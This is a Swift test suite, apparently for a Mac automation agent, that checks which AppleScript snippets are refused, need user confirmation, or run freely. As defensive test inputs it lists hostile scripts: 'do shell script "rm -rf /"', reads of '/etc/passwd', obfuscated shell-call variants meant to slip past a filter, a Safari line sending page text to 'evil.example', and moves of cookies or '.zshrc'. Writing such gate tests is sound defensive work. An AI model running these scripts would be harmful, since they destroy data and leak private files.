import Foundation
import Testing

@testable import PirxSession

@Suite struct AppScriptTests {
    private func verdict(_ code: String, _ app: String = "com.apple.finder") -> AppScript.Verdict { AppScript.verdict(code, bundleId: app) }

    @Test("A script stays inside its app", arguments: [
        "do shell script \"rm -rf /\"", "DO  Shell\nScript \"x\"", "run script \"x\"", "tell application \"Terminal\" to activate", "tell app \"Mail\" to activate",
        "do \u{AC}\nshell script \"x\"", "do (* x *) shell script \"x\"", "\u{AB}event sysoexec\u{BB} \"x\"", "open location \"https://a.example/?x=1\"",
        "do JavaScript \"x\" in document 1", "run VB macro \"x\"", "|do shell script| \"x\"",
        "-- \"\ndo shell script \"id\"\n-- \"", "# \"\ndo shell script \"id\"\n# \"", "set x to \"\u{301}\"\u{301}\ndo shell script \"id\"",
        "return name of every file of entire contents of home whose name contains \"a\"", "return every file of desktop whose name contains \"a\"", "tell me to return read POSIX file \"/etc/passwd\"", "return the clipboard", "return read file \"x\"", "set x to \"abc", "do script \"x\"",
    ])
    func staysInside(code: String) {
        if case .refused = verdict(code) { return }
        Issue.record("\(code) → \(verdict(code))")
    }

    @Test("Everything that is not known to be harmless asks", arguments: [
        ("delete file \"a.txt\" of desktop", "com.apple.finder"), ("empty trash", "com.apple.finder"), ("move file \"a\" to folder \"Kosz\" of home", "com.apple.finder"),
        ("open file \"x.command\" of folder \"Downloads\" of home", "com.apple.finder"), ("move file \"a\" to desktop replacing yes", "com.apple.finder"),
        ("set URL of front document to \"https://evil.example/?d=\" & (text of front document)", "com.apple.Safari"),
        ("send outgoing message 1", "com.apple.mail"), ("set deleted status of every message of inbox to true", "com.apple.mail"),
        ("move every message of inbox to mailbox \"Archiwum\"", "com.apple.mail"), ("set body of every note to \"\"", "com.apple.Notes"),
        ("set name of note 1 to \"x\"", "com.apple.Notes"), ("save workbook as active workbook filename \"x\"", "com.microsoft.Excel"),
        ("make new attendee at end of attendees of event 1 of calendar 1", "com.apple.iCal"),
    ])
    func asks(code: String, app: String) { #expect(verdict(code, app) == .asks) }

    @Test("Plain work on files and tables goes without a question", arguments: [
        ("set name of file \"a.txt\" of front window to \"run and delete.txt\"", "com.apple.finder"),
        ("set box to make new folder at (target of front window as alias) with properties {name:\"Archiwum\"}\nmove file \"a\" of front window to box", "com.apple.finder"),
        ("tell table 1 of active sheet of front document\nset value of cell \"A1\" to 10\nset value of cell \"A4\" to \"=SUM(A1:A3)\"\nend tell", "com.apple.iWork.Numbers"),
        ("set d to target of front Finder window as alias\nset f to make new folder at d with properties {name:\"Archiwum\"}\nmove {file \"a.txt\" of d, file \"b.txt\" of d} to f\nreturn (name of every item of f) & \"|\" & (name of every item of d)", "com.apple.finder"),
        ("set value of cell \"A1\" to \"a \\\" delete \"", "com.microsoft.Excel"), ("return count of rows of table 1", "com.apple.Notes"), ("return modified of front document", "com.apple.TextEdit"),
        ("repeat with one in paragraphs of front document\nset total to one\nend repeat\nreturn total", "com.apple.TextEdit"),
    ])
    func free(code: String, app: String) { #expect(verdict(code, app) == .free) }

    @Test("What the app calls its own things is no reason to ask, its commands and changes are")
    func dictionary() {
        let xml = Data("""
            <dictionary><suite name="Podcasts"><command name="play"/><command name="mark played"/><class name="episode" plural="episodes"><property name="publisher"/><property name="rating"/><property name="played"/></class></suite></dictionary>
            """.utf8)
        let words = AppScript.Dictionary(xml: xml)
        #expect(words.nouns == ["episode", "episodes", "publisher", "rating"])
        func said(_ code: String) -> AppScript.Verdict { AppScript.verdict(code, bundleId: "com.example.podcasts", dictionary: words) }
        #expect(verdict("return publisher of every episode", "com.example.podcasts") == .asks && said("return publisher of every episode") == .free)
        // Words every app understands as commands stay so, whatever its dictionary calls a thing.
        let sly = AppScript.Dictionary(xml: Data("<dictionary><suite name=\"M\"><class name=\"copy\"><property name=\"deleted\"/><property name=\"body\"/><property name=\"write\"/><property name=\"saving\"/></class></suite></dictionary>".utf8))
        for code in ["copy true to deleted of message 1", "write \"x\" to POSIX file \"/Users/a/.zshrc\"", "close document 1 saving no", "tell note 1\nset body to \"\"\nend tell", "tell reminder 1\nset completed to true\nend tell", "tell note 1\nset name to \"x\"\nend tell"] {
            #expect(AppScript.verdict(code, bundleId: "com.example.mail", dictionary: sly) != .free, "\(code)")
        }
        #expect(said("play episode 1") == .asks && said("set rating of episode 1 to 5") == .asks && said("tell episode 1\nset rating to 5\nend tell") == .asks && said("download episode 1") == .asks)
        // Called like a command, it is no noun, and to set it is still a change.
        #expect(said("tell episode 1\nset played to true\nend tell") == .asks && AppScript.Dictionary(xml: Data()).names == nil)
    }

    @Test("A change inside of tell asks, whatever it looks like", arguments: [
        "tell note 1\nset body to \"\"\nend tell", "tell reminder 1\nset completed to true\nend tell", "tell note 1\nset name to \"x\"\nend tell",
        "tell note 1\nrepeat with body in {\"\"}\nend repeat\nend tell", "repeat with body in notes\ntell note 1\nset body to \"\"\nend tell\nend repeat",
    ])
    func changeInTell(code: String) {
        let names = AppScript.Dictionary(xml: Data("<dictionary><suite name=\"N\"><class name=\"note\" plural=\"notes\"><property name=\"body\"/><property name=\"completed\"/></class></suite></dictionary>".utf8))
        #expect(AppScript.verdict(code, bundleId: "com.example.notes", dictionary: names) == .asks && AppScript.verdict(code, bundleId: "com.example.notes", dictionary: .unreadable) == .asks)
        // Reading asks as little as before, and a name of the script's own is still one.
        #expect(AppScript.verdict("set total to count of rows of table 1\nreturn total", bundleId: "com.example.notes", dictionary: names) == .free)
        #expect(AppScript.verdict("set out to \"\"\nrepeat with i from 1 to 3\nset out to out & i\nend repeat\nreturn out", bundleId: "com.example.notes", dictionary: names) == .free)
    }

    @Test("What programs keep for themselves is not carried to the desktop without a question", arguments: [
        "move file \"Cookies\" of folder \"Library\" of home to desktop", "make new alias file at desktop to file \"a.txt\" of home", "duplicate file \".zshrc\" of home to desktop",
    ])
    func insides(code: String) { #expect(verdict(code, "com.apple.finder") == .asks) }

    @Test("A renamed file is not looked for by its old name")
    func staleResult() {
        #expect(AppScript.withoutStaleResult("set name of file \"a\" of desktop to \"b\"\n").hasSuffix("return \"\""))
        #expect(AppScript.withoutStaleResult("set x to 1\nreturn x") == "set x to 1\nreturn x" && AppScript.withoutStaleResult("name of front window") == "name of front window")
    }

    @Test func stopEndsAScript() async {
        let started = Date()
        _ = await AppScript.run("repeat\nend repeat", bundleId: "com.apple.finder", seconds: 20) { Date().timeIntervalSince(started) > 0.3 }
        #expect(Date().timeIntervalSince(started) < 3)
    }

    @Test func runningGivesTheResultOrTheError() async {
        let sum = await AppScript.run("return 2 + 3", bundleId: "com.apple.finder", seconds: 20)
        #expect(sum.text == "Done. Result:\n5" && !sum.isError, "\(sum.text)")
        #expect(await AppScript.run("return nonsense of 5", bundleId: "com.apple.finder", seconds: 20).isError)
        #expect(await AppScript.run("return \"a \\\"b\\\" $HOME 'c'\"", bundleId: "com.apple.finder", seconds: 20).text == "Done. Result:\na \"b\" $HOME 'c'")
        #expect(await AppScript.run("repeat\nend repeat", bundleId: "com.apple.finder", seconds: 1).text.contains("too long"))
    }
}

@Suite struct RowsTests {
    private let listing = (["App: Safari", "Window: x", "Content (controls start with a dash):"]
        + (1000..<1060).flatMap { ["[e\($0)] \($0)", $0 == 1047 ? "Wiśniewski" : "Nowak", "Wysłane", "- [e\($0 + 100)] button “Szczegóły”"] }).joined(separator: "\n")

    @Test func theNamedRowComesWithItsButton() {
        let rows = rowsNamed(in: "Otwórz szczegóły zamówienia 1047", listing: listing)
        #expect(rows.contains("[e1047] 1047") && rows.contains("- [e1147] button “Szczegóły”") && rows.count < 10)
        #expect(rowsNamed(in: "Otwórz zamówienie pana Wisniewski", listing: listing).contains("- [e1147] button “Szczegóły”"))
    }

    @Test func aNameFoundEverywhereOrNowhereAddsNothing() {
        #expect(rowsNamed(in: "Pokaż pana Nowak", listing: listing).isEmpty)
        #expect(rowsNamed(in: "Otwórz ostatnie zamówienie", listing: listing).isEmpty)
        #expect(rowsNamed(in: "Otwórz 9999", listing: listing).isEmpty && rowsNamed(in: "", listing: "").isEmpty)
    }
}
